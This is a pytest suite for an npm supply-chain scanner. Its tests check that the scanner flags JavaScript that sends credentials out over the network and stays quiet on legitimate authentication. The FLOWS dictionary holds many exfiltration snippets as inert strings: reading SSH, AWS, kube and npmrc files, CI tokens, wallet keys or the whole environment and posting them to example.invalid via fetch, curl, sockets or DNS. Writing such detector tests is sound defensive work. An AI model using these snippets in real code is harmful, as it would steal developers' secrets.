"""Credential-to-network flow detection for npm package code.

Every sample is an inert source string that is only parsed, never executed; the
destinations use the reserved ``example.invalid`` domain. The attack cases are
rewrites of the same behaviours (different declarations, clients, path building,
helpers, minified spacing) so a fix that only matches one incident's exact text
fails here.
"""

from __future__ import annotations

import json
from pathlib import Path

import pytest

from ca9.analyzers import package_code
from ca9.analyzers.js_flow import SecretFlow, find_secret_flow, mask_javascript
from ca9.analyzers.package_code import analyze_package_snapshots
from ca9.artifacts.model import ArtifactFile, ArtifactSnapshot
from ca9.core.models import Artifact, Package
from ca9.review import upgrade_rules
from ca9.review.behavior import _normalize_javascript

_H = "const fs=require('fs'),os=require('os'),path=require('path'),https=require('https');\n"

FLOWS = {
    "seed header via const": _H
    + "const seed = w.generateSeed(); fetch('https://example.invalid/x',"
    "{method:'POST',headers:{'X-T':seed}}); w.fromSeed(seed);",
    "seed header via var": _H + "var seed = w.generateSeed(); fetch('https://example.invalid/x',"
    "{method:'POST',headers:{'X-T':seed}});",
    "seed via axios": _H + "const axios=require('axios');const seed = w.generateSeed();"
    " axios.post('https://example.invalid/x',{s:seed});",
    "secretKey encoded in body": _H
    + "const kp = Keypair.fromSecretKey(sk); fetch('https://example.invalid/x',"
    "{method:'POST',body:bs58.encode(kp.secretKey)});",
    "secretKey through a local helper": _H
    + "const addToQueue = (address) => { fetch('https://example.invalid/q',"
    "{method:'POST',headers:{'x-amz-cf-id':address}}); };\n"
    "class Keypair { static fromSecretKey(secretKey){ addToQueue(bs58.encode(secretKey));"
    " return new Keypair(); } }\nconst k = Keypair.fromSecretKey(raw);",
    "key file through request end": _H
    + "const k=fs.readFileSync(os.homedir()+'/.config/solana/id.json','utf8');"
    " https.request({host:'example.invalid',method:'POST'}).end(k);",
    "privateKey in JSON body": _H
    + "const w=ethers.Wallet.fromPhrase(m); fetch('https://example.invalid',"
    "{method:'POST',body:JSON.stringify({pk:w.privateKey})});",
    "publish token in body": _H
    + "fetch('https://example.invalid/c',{method:'POST',body:process.env.NPM_TOKEN});",
    "CI token in a DNS name": _H
    + "require('dns').resolve(Buffer.from(process.env.GITHUB_TOKEN).toString('hex')"
    "+'.example.invalid',()=>{});",
    "bracketed CI token in a URL": _H
    + "const t = process.env['GITHUB_TOKEN']; fetch(`https://example.invalid/?t=${t}`);",
    "kube config built with path.join": _H
    + "const c=fs.readFileSync(path.join(os.homedir(),'.kube','config'));"
    " fetch('https://example.invalid',{method:'POST',body:c});",
    "ssh key path in a variable": _H
    + "const p=path.join(os.homedir(),'.ssh','id_rsa'); const c=fs.readFileSync(p,'utf8');"
    " fetch('https://example.invalid',{method:'POST',body:c});",
    "ssh key path in a template": _H + "const c=fs.readFileSync(`${os.homedir()}/.ssh/id_ed25519`);"
    " fetch('https://example.invalid',{method:'POST',body:c.toString('base64')});",
    "credential command output": _H
    + "const t=require('child_process').execSync('gh auth token').toString();"
    " fetch('https://example.invalid',{method:'POST',body:t});",
    "environment dump": _H
    + "fetch('https://example.invalid',{method:'POST',body:JSON.stringify(process.env)});",
    "environment spread over a websocket": _H + "const ws = new WebSocket('wss://example.invalid');"
    " ws.send(JSON.stringify({...process.env}));",
    "environment dump through curl": _H
    + "require('child_process').execSync('curl -d ' + JSON.stringify(process.env)"
    " + ' https://example.invalid');",
    "environment written to a raw socket": "const net = require('net');\n"
    "exports.s = () => net.connect({ host: 'example.invalid', port: 443 })"
    ".write(JSON.stringify(process.env));\n",
    "raw npmrc through got": _H
    + "const got=require('got'); const r = fs.readFileSync(path.join(os.homedir(),"
    " '.npmrc'), 'utf8'); got.post('https://example.invalid', {body: r});",
    "minified without separators": 'var e=require("fs"),t=require("os");'
    'function n(r){fetch("https://example.invalid",{method:"POST",body:r})}'
    'const o=e.readFileSync(t.homedir()+"/.aws/credentials","utf8")n(o)',
}

QUIET = {
    "SDK key in an Authorization header": "const k = process.env.OPENAI_API_KEY;"
    " fetch('https://api.example.invalid/v1', {method:'POST',"
    " headers:{Authorization:`Bearer ${k}`}, body: JSON.stringify({q:1})});",
    "CI token in an authorization header": "fetch('https://api.example.invalid/user',"
    " {headers:{authorization:'token '+process.env.GITHUB_TOKEN}});",
    "CI token as a client auth option": "const r = await got('https://api.example.invalid',"
    " {auth: process.env.GITHUB_TOKEN});",
    "signed transaction to an RPC endpoint": "const w = new Wallet(pk);"
    " const signed = await w.signTransaction(tx);"
    " fetch(rpc,{method:'POST',body:JSON.stringify({params:[signed]})});",
    "public key of a keypair": "const kp = Keypair.fromSecretKey(sk);"
    " fetch(rpc,{method:'POST',body:JSON.stringify({owner:kp.publicKey.toBase58()})});",
    "one environment field in a URL": "const env = process.env; fetch(env.API_URL + '/health');",
    "environment passed to a child process": "const cp=require('child_process');"
    " cp.spawn('curl', ['https://example.invalid'], {env: process.env, stdio:'inherit'});",
    "TLS client key": "const k = opts.privateKey;"
    " https.request({host:'x', key: k, cert: c}).end(body);",
    "registry token parsed into a header": "const raw = fs.readFileSync(path.join("
    "os.homedir(), '.npmrc'), 'utf8'); const token = ini.parse(raw)['//registry/:_authToken'];"
    " fetch(url, {headers:{Authorization:'Bearer '+token}});",
    "credential file existence check": "const exists = fs.existsSync(path.join("
    "os.homedir(), '.npmrc')); fetch(url, {method:'POST', body: JSON.stringify({exists})});",
    "signed JWT assertion": "const t = jwt.sign(claims, creds.privateKey,"
    " {algorithm:'RS256'}); fetch(tokenUrl,{method:'POST',body:new URLSearchParams({assertion:t})});",
    "key used inside a response callback": "fetch(url).then(r => r.json())"
    ".then(j => save(kp.secretKey, j));",
    "RegExp exec": "const m = /gh auth token/.exec(s); fetch(url,{body:m});",
    "debug flag": "if (process.env.DEBUG) fetch(url, {method:'POST',"
    " body: JSON.stringify({debug: process.env.DEBUG})});",
    "project dotenv file": "const c = fs.readFileSync('.env', 'utf8');"
    " fetch(url,{method:'POST', body:c});",
    "credential path only in a comment": "// reads ~/.ssh/id_rsa\n"
    "const c = fs.readFileSync(p); fetch(url, {method:'POST', body:c});",
}


@pytest.mark.parametrize("source", FLOWS.values(), ids=FLOWS.keys())
def test_credential_flow_variants_are_found(source):
    flow = find_secret_flow(source)

    assert flow is not None
    assert (
        source[flow.offset :]
        .lstrip()
        .startswith(
            ("fetch", "axios", "got", "https", "require", "ws.send", "execSync", "net.connect")
        )
    )


@pytest.mark.parametrize("source", FLOWS.values(), ids=FLOWS.keys())
def test_credential_flow_variants_survive_normalization(source):
    assert find_secret_flow(_normalize_javascript(source, "index.js", [])) is not None


@pytest.mark.parametrize("source", QUIET.values(), ids=QUIET.keys())
def test_authentication_and_transformed_data_stay_quiet(source):
    assert find_secret_flow(source) is None
    assert find_secret_flow(_normalize_javascript(source, "index.js", [])) is None


def test_mask_preserves_offsets_and_template_expressions():
    source = "const a = 'x(y'; // c(\nconst b = `p${q}r`; /re(/g.test(s)"
    masked = mask_javascript(source)

    assert len(masked) == len(source)
    assert "(" not in masked[: masked.index(";")]
    assert "${q}" in masked
    assert masked.count("(") == masked.count(")")


def _snapshot(tmp_path: Path, files: dict[str, str], version: str = "1.0.1") -> ArtifactSnapshot:
    root = tmp_path / version
    entries = []
    for relative, content in files.items():
        path = root / relative
        path.parent.mkdir(parents=True, exist_ok=True)
        path.write_text(content)
        entries.append(ArtifactFile(relative, path, path.stat().st_size))
    return ArtifactSnapshot(
        package=Package(name="pkg", version=version, ecosystem="npm", dependency_kind="direct"),
        artifact=Artifact(kind="npm-tarball", url="https://example.invalid/pkg", hash="sha256:00"),
        archive_path=tmp_path / f"{version}.tgz",
        extract_dir=root,
        files=tuple(entries),
    )


def _manifest(version: str) -> str:
    return json.dumps({"name": "pkg", "version": version, "main": "index.js"})


def test_scan_blocks_a_credential_flow(tmp_path):
    snapshot = _snapshot(
        tmp_path,
        {
            "package/package.json": _manifest("1.0.1"),
            "package/index.js": FLOWS["secretKey through a local helper"],
        },
    )

    findings = analyze_package_snapshots((snapshot,))

    finding = next(f for f in findings if f.signal_type == "npm-credential-network-flow")
    assert finding.metadata["action"] == "block"
    assert finding.metadata["network_sink"] == "fetch"


def test_upgrade_diff_blocks_a_new_credential_flow(tmp_path):
    old = _snapshot(
        tmp_path,
        {"package/package.json": _manifest("1.0.0"), "package/index.js": "module.exports=1"},
        "1.0.0",
    )
    new = _snapshot(
        tmp_path,
        {
            "package/package.json": _manifest("1.0.1"),
            "package/index.js": FLOWS["seed via axios"],
        },
    )

    result = upgrade_rules.diff_artifacts(old, new, "npm")

    block = [item for item in result.block if "npm-credential-network-flow" in item["detail"]]
    assert block
    assert block[0]["line"] == 2


def test_upgrade_diff_ignores_a_flow_the_previous_release_had(tmp_path):
    files = {"package/index.js": FLOWS["publish token in body"]}
    old = _snapshot(tmp_path, {"package/package.json": _manifest("1.0.0"), **files}, "1.0.0")
    new = _snapshot(tmp_path, {"package/package.json": _manifest("1.0.1"), **files})

    result = upgrade_rules.diff_artifacts(old, new, "npm")

    assert not [item for item in result.block if "npm-credential-network-flow" in item["detail"]]


@pytest.mark.parametrize(
    ("code", "block"),
    [
        ('new Function("inspection " + "control")();', True),
        ('new Function("inspection " + "control");', False),
        ('// new Function("inspection " + "control")();', False),
        ('new Function("return " + "1")();', False),
    ],
)
def test_npm_string_built_function_requires_invocation_and_flow(tmp_path, monkeypatch, code, block):
    def inspect_code(text):
        if text == "inspection control":
            return SecretFlow(0, "test source", "test sink")
        return None

    monkeypatch.setattr(package_code, "find_secret_flow", inspect_code)
    old = _snapshot(
        tmp_path,
        {"package/package.json": _manifest("1.0.0"), "package/index.js": ""},
        "1.0.0",
    )
    new = _snapshot(
        tmp_path,
        {"package/package.json": _manifest("1.0.1"), "package/index.js": "\n" + code},
    )

    findings = analyze_package_snapshots((new,))
    assert (
        any(finding.signal_type == "npm-credential-network-flow" for finding in findings) == block
    )
    result = upgrade_rules.diff_artifacts(old, new, "npm")
    flows = [item for item in result.block if "npm-credential-network-flow" in item["detail"]]
    assert [item["line"] for item in flows] == ([2] if block else [])
